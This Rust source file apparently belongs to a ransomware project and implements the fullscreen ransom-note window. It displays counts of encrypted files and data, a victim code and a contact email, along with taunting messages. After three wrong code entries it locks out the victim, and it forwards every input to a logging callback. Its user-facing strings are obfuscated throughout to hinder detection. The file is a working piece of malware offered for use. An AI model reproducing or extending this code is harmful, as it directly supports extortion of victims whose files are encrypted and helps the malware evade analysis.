use crate::gui::radio;
// src/gui/mod.rs
use crate::{gui::radio::play_zero, gui::radio::play_za_warudo};
use destroyer::Helper;
use eframe::egui;
use egui::{Color32, CornerRadius, Margin, Stroke, Visuals};
use rust_code_obfuscator::obfuscate_string;

use std::sync::Arc;
use std::time::{Duration, Instant};

fn wallpaper_bytes() -> &'static [u8] {
    include_bytes!("../../assets/dio.png")
}

fn shade(base: Color32, scale: f32, alpha: u8) -> Color32 {
    let [r, g, b, _] = base.to_array();
    Color32::from_rgba_unmultiplied(
        ((r as f32 * scale).clamp(0.0, 255.0)) as u8,
        ((g as f32 * scale).clamp(0.0, 255.0)) as u8,
        ((b as f32 * scale).clamp(0.0, 255.0)) as u8,
        alpha,
    )
}

fn no_icon() -> Arc<egui::IconData> {
    Arc::new(egui::IconData {
        rgba: Vec::new(),
        width: 0,
        height: 0,
    })
}

fn obf(s: impl std::fmt::Display) -> String {
    s.to_string()
}

pub type SubmitCallback = Box<dyn FnMut(String) + Send + 'static>;

#[derive(Debug, Clone, Copy, Default)]
pub struct GuiStats {
    pub files_locked: u64,
    pub data_size: u64,
}

pub struct GUI_window {
    title: String,
    email: String,
    code: String,
    base_color: Color32,
    on_submit: Option<SubmitCallback>,
    stats: GuiStats,
}

impl GUI_window {
    pub fn new(code: String, base_color: Color32) -> GUI_window {
        GUI_window {
            title: Helper::global_var::program_name().to_string(),
            email: Helper::global_var::contact_email().to_string(),
            code,
            base_color,
            on_submit: None,
            stats: GuiStats::default(),
        }
    }

    pub fn with_stats(mut self, files_locked: u64, data_size: u64) -> Self {
        self.stats = GuiStats {
            files_locked,
            data_size,
        };
        self
    }

    pub fn with_on_submit(mut self, cb: SubmitCallback) -> Self {
        self.on_submit = Some(cb);
        self
    }

    pub fn build_gui(&mut self) -> &Self {
        let title = self.title.clone();
        let email = self.email.clone();
        let code = self.code.clone();
        let base_color = self.base_color;
        let on_submit = self.on_submit.take();
        let stats = self.stats;

        let lock_suffix = obf(obfuscate_string!(".lock"));
        let window_title = format!("{}{}", self.title, lock_suffix);

        radio::play_za_warudo();

        let options = eframe::NativeOptions {
            viewport: egui::ViewportBuilder::default()
                .with_title(&window_title)
                .with_resizable(false)
                .with_fullscreen(true)
                .with_visible(true)
                .with_icon(no_icon()),
            ..Default::default()
        };

        if let Err(e) = eframe::run_native(
            &window_title.clone(),
            options,
            Box::new(move |cc| {
                egui_extras::install_image_loaders(&cc.egui_ctx);
                apply_theme(&cc.egui_ctx, base_color);
                Ok(Box::new(GuiApp {
                    title,
                    email,
                    code,
                    base_color,
                    input: String::new(),
                    last_submit: None,
                    on_submit,
                    started_at: Instant::now(),
                    focus_requested: false,
                    stats,
                    attempts: 0,
                    locked: false,
                }))
            }),
        ) {
            eprintln!("[gui] eframe failed: {e}");
        }

        self
    }
}

fn apply_theme(ctx: &egui::Context, base: Color32) {
    let mut visuals = Visuals::dark();

    visuals.panel_fill = shade(base, 0.06, 255);
    visuals.window_fill = shade(base, 0.09, 255);
    visuals.extreme_bg_color = shade(base, 0.03, 255);
    visuals.override_text_color = Some(shade(base, 1.0, 230));

    visuals.widgets.noninteractive.bg_stroke = Stroke::new(1.0, shade(base, 0.20, 255));
    visuals.widgets.noninteractive.fg_stroke = Stroke::new(1.0, shade(base, 0.60, 255));
    visuals.widgets.inactive.fg_stroke = Stroke::new(1.0, shade(base, 0.80, 255));
    visuals.widgets.hovered.fg_stroke = Stroke::new(1.5, shade(base, 1.0, 255));
    visuals.widgets.active.fg_stroke = Stroke::new(1.5, shade(base, 1.0, 255));

    visuals.selection.bg_fill = shade(base, 0.45, 255);
    visuals.selection.stroke = Stroke::new(1.0, shade(base, 1.0, 255));

    ctx.set_visuals(visuals);
}

struct GuiApp {
    title: String,
    email: String,
    code: String,
    base_color: Color32,
    input: String,
    last_submit: Option<String>,
    on_submit: Option<SubmitCallback>,
    started_at: Instant,
    focus_requested: bool,
    stats: GuiStats,
    attempts: u32,
    locked: bool,
}

impl eframe::App for GuiApp {
    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        // ---- Palette -----------------------------------------------------
        let base = self.base_color;
        let accent = shade(base, 1.0, 255);
        let muted = shade(base, 0.55, 200);
        let body_text = shade(base, 0.95, 235);
        let data_text = shade(base, 1.0, 245);
        let card_fill = Color32::from_black_alpha(215);
        let data_fill = Color32::from_black_alpha(160);
        let data_border = shade(base, 0.30, 255);
        let jojo_gold = Color32::from_rgb(212, 175, 55);

        let files_str = human_count(self.stats.files_locked);
        let bytes_str = human_bytes(self.stats.data_size);
        let rank = rank_for(self.stats.files_locked);

        // ---- Wallpaper ---------------------------------------------------
        let rect = ui.max_rect();
        egui::Image::from_bytes("bytes://wallpaper.jpg", wallpaper_bytes().to_vec())
            .tint(Color32::from_white_alpha(128))
            .fit_to_exact_size(rect.size())
            .paint_at(ui, rect);

        paint_scanlines(ui, rect, Color32::from_black_alpha(28));

        let _t = self.started_at.elapsed().as_secs_f32();

        // ---- HUD top bar -------------------------------------------------
        egui::TopBottomPanel::top("hud_top")
            .frame(
                egui::Frame::default()
                    .fill(Color32::from_rgba_unmultiplied(8, 10, 20, 220))
                    .stroke(Stroke::new(1.0, jojo_gold.gamma_multiply(0.6)))
                    .inner_margin(Margin::symmetric(24, 10)),
            )
            .show_inside(ui, |ui| {
                ui.horizontal(|ui| {
                    let lock_suffix = obf(obfuscate_string!(".lock"));
                    ui.label(
                        egui::RichText::new(
                            format!("{}{}", self.title, lock_suffix).to_uppercase(),
                        )
                        .size(18.0)
                        .strong()
                        .monospace()
                        .color(jojo_gold),
                    );
                    ui.add_space(18.0);
                    hud_stat(
                        ui,
                        obf(obfuscate_string!("FILES ENCRYPTED")),
                        &files_str,
                        accent,
                    );
                    hud_stat(
                        ui,
                        obf(obfuscate_string!("DATA ENCRYPTED")),
                        &bytes_str,
                        jojo_gold,
                    );
                    hud_stat(ui, obf(obfuscate_string!("RANK")), &rank, muted);
                });
            });

        // ---- Central panel -----------------------------------------------
        egui::CentralPanel::default()
            .frame(egui::Frame::NONE)
            .show_inside(ui, |ui| {
                let full = ui.available_rect_before_wrap();
                let card_width = 620.0;
                let card_height = 640.0;
                let x = full.center().x - card_width / 2.0;
                let y = full.center().y - card_height / 2.0;

                ui.allocate_new_ui(
                    egui::UiBuilder::new().max_rect(egui::Rect::from_min_size(
                        egui::pos2(x, y),
                        egui::vec2(card_width, card_height),
                    )),
                    |ui| {
                        egui::Frame::default()
                            .fill(card_fill)
                            .stroke(Stroke::new(3.0, jojo_gold))
                            .corner_radius(CornerRadius::same(4))
                            .inner_margin(Margin::symmetric(30, 24))
                            .show(ui, |ui| {
                                ui.set_width(card_width - 60.0);

                                ui.add_space(4.0);
                                ui.separator();
                                ui.add_space(8.0);

                                ui.vertical_centered(|ui| {
                                    let lock_suffix = obf(obfuscate_string!(".lock"));
                                    ui.label(
                                        egui::RichText::new(
                                            format!("{}{}", self.title, lock_suffix)
                                                .to_uppercase(),
                                        )
                                        .size(32.0)
                                        .color(jojo_gold)
                                        .strong()
                                        .monospace(),
                                    );
                                    ui.add_space(2.0);
                                    ui.label(
                                        egui::RichText::new(obf(obfuscate_string!(
                                            "Your files have been drafted into my collection. Nothing personal."
                                        )))
                                        .size(14.0)
                                        .color(body_text),
                                    );
                                    ui.label(
                                        egui::RichText::new(obf(obfuscate_string!(
                                            "No speedrun strats will recover them. Trust me, I tried."
                                        )))
                                        .size(12.0)
                                        .color(muted)
                                        .italics(),
                                    );

                                    ui.add_space(16.0);

                                    ui.columns(2, |cols| {
                                        stat_card(
                                            &mut cols[0],
                                            obf(obfuscate_string!("FILES ENCRYPTED")),
                                            &files_str,
                                            accent,
                                            data_fill,
                                            data_border,
                                        );
                                        stat_card(
                                            &mut cols[1],
                                            obf(obfuscate_string!("DATA ENCRYPTED")),
                                            &bytes_str,
                                            jojo_gold,
                                            data_fill,
                                            data_border,
                                        );
                                    });

                                    ui.add_space(14.0);

                                    section_header(
                                        ui,
                                        obf(obfuscate_string!(
                                            "To unlock them, contact me with your encryption code"
                                        )),
                                        muted,
                                    );
                                    egui::Frame::default()
                                        .fill(data_fill)
                                        .stroke(Stroke::new(1.0, data_border))
                                        .corner_radius(CornerRadius::same(2))
                                        .inner_margin(Margin::symmetric(20, 10))
                                        .show(ui, |ui| {
                                            ui.label(
                                                egui::RichText::new(&self.email)
                                                    .size(16.0)
                                                    .color(data_text)
                                                    .monospace(),
                                            );
                                        });

                                    ui.add_space(12.0);

                                    section_header(
                                        ui,
                                        obf(obfuscate_string!("Your encryption code is")),
                                        muted,
                                    );
                                    egui::Frame::default()
                                        .fill(data_fill)
                                        .stroke(Stroke::new(1.0, data_border))
                                        .corner_radius(CornerRadius::same(2))
                                        .inner_margin(Margin::symmetric(20, 10))
                                        .show(ui, |ui| {
                                            ui.label(
                                                egui::RichText::new(&self.code)
                                                    .size(18.0)
                                                    .color(accent)
                                                    .monospace()
                                                    .strong(),
                                            );
                                        });

                                    ui.add_space(16.0);

                                    // ---- Input + SUBMIT ----
                                    let attempts_left = 3u32.saturating_sub(self.attempts);

                                    section_header(
                                        ui,
                                        obf(obfuscate_string!("ENTER RESPONSE")),
                                        muted,
                                    );

                                    // Attempts indicator
                                    let attempts_color = if attempts_left == 0 {
                                        Color32::from_rgb(220, 60, 60)
                                    } else if attempts_left == 1 {
                                        Color32::from_rgb(230, 150, 40)
                                    } else {
                                        muted
                                    };
                                    let attempts_prefix =
                                        obf(obfuscate_string!("attempts left: "));
                                    ui.label(
                                        egui::RichText::new(format!(
                                            "{}{} / 3",
                                            attempts_prefix, attempts_left
                                        ))
                                        .size(11.0)
                                        .monospace()
                                        .italics()
                                        .color(attempts_color),
                                    );
                                    ui.add_space(4.0);

                                    let mut submitted = false;
                                    let row_width = ui.available_width();
                                    let button_w = 132.0;
                                    let spacing = 10.0;
                                    let field_w = (row_width - button_w - spacing).max(120.0);

                                    egui::Frame::default()
                                        .fill(Color32::from_black_alpha(190))
                                        .stroke(Stroke::new(
                                            1.5,
                                            jojo_gold.gamma_multiply(0.7),
                                        ))
                                        .corner_radius(CornerRadius::same(10))
                                        .inner_margin(Margin::symmetric(8, 6))
                                        .show(ui, |ui| {
                                            ui.horizontal(|ui| {
                                                let te = egui::TextEdit::singleline(
                                                    &mut self.input,
                                                )
                                                .hint_text(obf(obfuscate_string!(
                                                    "Submit Your Code here"
                                                )))
                                                .font(egui::TextStyle::Monospace)
                                                .desired_width(field_w)
                                                .margin(Margin::symmetric(10, 8))
                                                .text_color(data_text)
                                                .frame(egui::Frame::NONE)
                                                .interactive(!self.locked);

                                                let resp = ui.add(te);

                                                if !self.focus_requested && !self.locked {
                                                    resp.request_focus();
                                                    self.focus_requested = true;
                                                }

                                                if !self.locked
                                                    && resp.lost_focus()
                                                    && ui.input(|i| {
                                                        i.key_pressed(egui::Key::Enter)
                                                    })
                                                {
                                                    submitted = true;
                                                }

                                                ui.add_space(spacing);

                                                let btn_color = if self.locked {
                                                    Color32::from_rgb(90, 90, 90)
                                                } else {
                                                    jojo_gold
                                                };

                                                let (rect, btn_resp) =
                                                    ui.allocate_exact_size(
                                                        egui::vec2(button_w, 34.0),
                                                        if self.locked {
                                                            egui::Sense::hover()
                                                        } else {
                                                            egui::Sense::click()
                                                        },
                                                    );

                                                let pressed = !self.locked
                                                    && btn_resp.is_pointer_button_down_on();
                                                let bottom = if pressed {
                                                    lerp_color(
                                                        btn_color,
                                                        Color32::BLACK,
                                                        0.25,
                                                    )
                                                } else {
                                                    btn_color
                                                };
                                                paint_vertical_gradient(
                                                    ui.painter(),
                                                    rect,
                                                    17,
                                                    btn_color,
                                                    bottom,
                                                );

                                                ui.painter().text(
                                                    rect.center(),
                                                    egui::Align2::CENTER_CENTER,
                                                    obf(obfuscate_string!("SUBMIT")),
                                                    egui::FontId::monospace(14.0),
                                                    Color32::BLACK,
                                                );

                                                if btn_resp.clicked() && !self.locked {
                                                    submitted = true;
                                                }
                                            });
                                        });

                                    if submitted
                                        && !self.input.is_empty()
                                        && !self.locked
                                    {
                                        let value = self.input.clone();
                                        self.last_submit = Some(value.clone());

                                        // Compare against the displayed code.
                                        // Replace this with real verification if needed.
                                        let normalized_input =
                                            value.trim().to_lowercase();
                                        let normalized_code =
                                            self.code.trim().to_lowercase();

                                        if normalized_input == normalized_code {
                                            // Success — no attempt consumed.
                                            if let Some(cb) = self.on_submit.as_mut() {
                                                cb(value);
                                            }
                                        } else {
                                            self.attempts += 1;
                                            if self.attempts >= 3 {
                                                self.locked = true;
                                            }
                                            // Still forward for logging.
                                            if let Some(cb) = self.on_submit.as_mut() {
                                                cb(value);
                                            }
                                        }

                                        self.input.clear();
                                    }

                                    // ---- Lockout banner ----
                                    if self.locked {
                                        ui.add_space(10.0);
                                        egui::Frame::default()
                                            .fill(Color32::from_rgba_unmultiplied(
                                                90, 10, 10, 200,
                                            ))
                                            .stroke(Stroke::new(
                                                2.0,
                                                Color32::from_rgb(220, 60, 60),
                                            ))
                                            .corner_radius(CornerRadius::same(6))
                                            .inner_margin(Margin::symmetric(16, 12))
                                            .show(ui, |ui| {
                                                ui.vertical_centered(|ui| {
                                                    ui.label(
                                                        egui::RichText::new(obf(
                                                            obfuscate_string!(
                                                                "GAME OVER"
                                                            ),
                                                        ))
                                                        .size(22.0)
                                                        .strong()
                                                        .monospace()
                                                        .color(Color32::from_rgb(
                                                            255, 80, 80,
                                                        )),
                                                    );
                                                    ui.add_space(4.0);
                                                    ui.label(
                                                        egui::RichText::new(obf(
                                                            obfuscate_string!(
                                                                "You had 3 tries. You used 3 tries. Now the files are mine forever."
                                                            ),
                                                        ))
                                                        .size(12.0)
                                                        .monospace()
                                                        .color(Color32::from_rgb(
                                                            255, 220, 220,
                                                        )),
                                                    );
                                                    ui.add_space(2.0);
                                                    ui.label(
                                                        egui::RichText::new(obf(
                                                            obfuscate_string!(
                                                                "Skill issue. Have fun explaining this to your boss."
                                                            ),
                                                        ))
                                                        .size(11.0)
                                                        .monospace()
                                                        .italics()
                                                        .color(Color32::from_rgb(
                                                            255, 180, 180,
                                                        )),
                                                    );
                                                });
                                            });

                                        ui.ctx().request_repaint();
                                    }

                                    if let Some(last) = &self.last_submit {
                                        ui.add_space(8.0);
                                        let prefix =
                                            obf(obfuscate_string!("TRANSMISSION LOG: "));
                                        ui.label(
                                            egui::RichText::new(format!(
                                                "{}{}",
                                                prefix, last
                                            ))
                                            .size(11.0)
                                            .monospace()
                                            .color(muted)
                                            .italics(),
                                        );
                                    }

                                    ui.add_space(14.0);

                                    ui.label(
                                        egui::RichText::new(obf(obfuscate_string!(
                                            "p.s. don't poke the encrypted files, they bite."
                                        )))
                                        .size(11.0)
                                        .color(muted)
                                        .italics(),
                                    );
                                    ui.label(
                                        egui::RichText::new(obf(obfuscate_string!(
                                            "God with you brother"
                                        )))
                                        .size(11.0)
                                        .color(muted)
                                        .italics(),
                                    );

                                    ui.add_space(6.0);
                                });
                            });
                    },
                );
            });

        ui.ctx().request_repaint_after(Duration::from_millis(33));
    }
}

// ---------- Helpers ----------

fn hud_stat(ui: &mut egui::Ui, label: impl Into<String>, value: &str, color: Color32) {
    ui.label(
        egui::RichText::new(label.into())
            .size(9.0)
            .monospace()
            .color(color.gamma_multiply(0.7)),
    );
    ui.label(
        egui::RichText::new(value)
            .size(13.0)
            .strong()
            .monospace()
            .color(color),
    );
    ui.add_space(16.0);
}

fn stat_card(
    ui: &mut egui::Ui,
    label: impl Into<String>,
    value: &str,
    color: Color32,
    fill: Color32,
    border: Color32,
) {
    egui::Frame::default()
        .fill(fill)
        .stroke(Stroke::new(1.0, border))
        .corner_radius(CornerRadius::same(4))
        .inner_margin(Margin::symmetric(14, 10))
        .show(ui, |ui| {
            ui.set_width(ui.available_width());
            ui.label(
                egui::RichText::new(label.into())
                    .size(9.0)
                    .monospace()
                    .color(color.gamma_multiply(0.7)),
            );
            ui.add_space(2.0);
            ui.label(
                egui::RichText::new(value)
                    .size(22.0)
                    .monospace()
                    .strong()
                    .color(color),
            );
        });
}

fn human_bytes(bytes: u64) -> String {
    let units: [String; 6] = [
        obf(obfuscate_string!("B")),
        obf(obfuscate_string!("KB")),
        obf(obfuscate_string!("MB")),
        obf(obfuscate_string!("GB")),
        obf(obfuscate_string!("TB")),
        obf(obfuscate_string!("PB")),
    ];
    let mut v = bytes as f64;
    let mut i = 0;
    while v >= 1024.0 && i < units.len() - 1 {
        v /= 1024.0;
        i += 1;
    }
    if i == 0 {
        format!("{} {}", bytes, units[0])
    } else {
        format!("{:.1} {}", v, units[i])
    }
}

fn human_count(n: u64) -> String {
    if n >= 1_000_000 {
        format!("{:.1}M", n as f64 / 1_000_000.0)
    } else if n >= 1_000 {
        format!("{:.1}K", n as f64 / 1_000.0)
    } else {
        n.to_string()
    }
}

fn rank_for(files: u64) -> String {
    match files {
        0 => obf(obfuscate_string!("VICTIM")),
        1..=10 => obf(obfuscate_string!("SCRIPT KIDDIE")),
        11..=100 => obf(obfuscate_string!("HACKERMAN")),
        101..=1_000 => obf(obfuscate_string!("ELITE")),
        1_001..=10_000 => obf(obfuscate_string!("LEGEND")),
        _ => obf(obfuscate_string!("WORLD ENDER")),
    }
}

fn paint_vertical_gradient(
    painter: &egui::Painter,
    rect: egui::Rect,
    corner_radius: u8,
    top: Color32,
    bottom: Color32,
) {
    const STEPS: usize = 16;
    let band_h = rect.height() / STEPS as f32;
    for i in 0..STEPS {
        let t = i as f32 / (STEPS - 1) as f32;
        let color = lerp_color(top, bottom, t);
        let band = egui::Rect::from_min_size(
            egui::pos2(rect.left(), rect.top() + band_h * i as f32),
            egui::vec2(rect.width(), band_h + 0.5),
        );
        let r = if i == 0 || i == STEPS - 1 {
            CornerRadius::same(corner_radius)
        } else {
            CornerRadius::ZERO
        };
        painter.rect_filled(band, r, color);
    }
}

fn lerp_color(a: Color32, b: Color32, t: f32) -> Color32 {
    let t = t.clamp(0.0, 1.0);
    let m = |x: u8, y: u8| ((x as f32) * (1.0 - t) + (y as f32) * t) as u8;
    Color32::from_rgba_unmultiplied(m(a.r(), b.r()), m(a.g(), b.g()), m(a.b(), b.b()), 255)
}

fn paint_scanlines(ui: &egui::Ui, rect: egui::Rect, color: Color32) {
    let painter = ui.painter();
    let mut y = rect.top();
    while y < rect.bottom() {
        painter.line_segment(
            [egui::pos2(rect.left(), y), egui::pos2(rect.right(), y)],
            Stroke::new(1.0, color),
        );
        y += 4.0;
    }
}

fn section_header(ui: &mut egui::Ui, text: impl Into<String>, color: Color32) {
    ui.label(
        egui::RichText::new(text.into())
            .size(10.0)
            .color(color)
            .strong()
            .monospace(),
    );
    ui.add_space(4.0);
}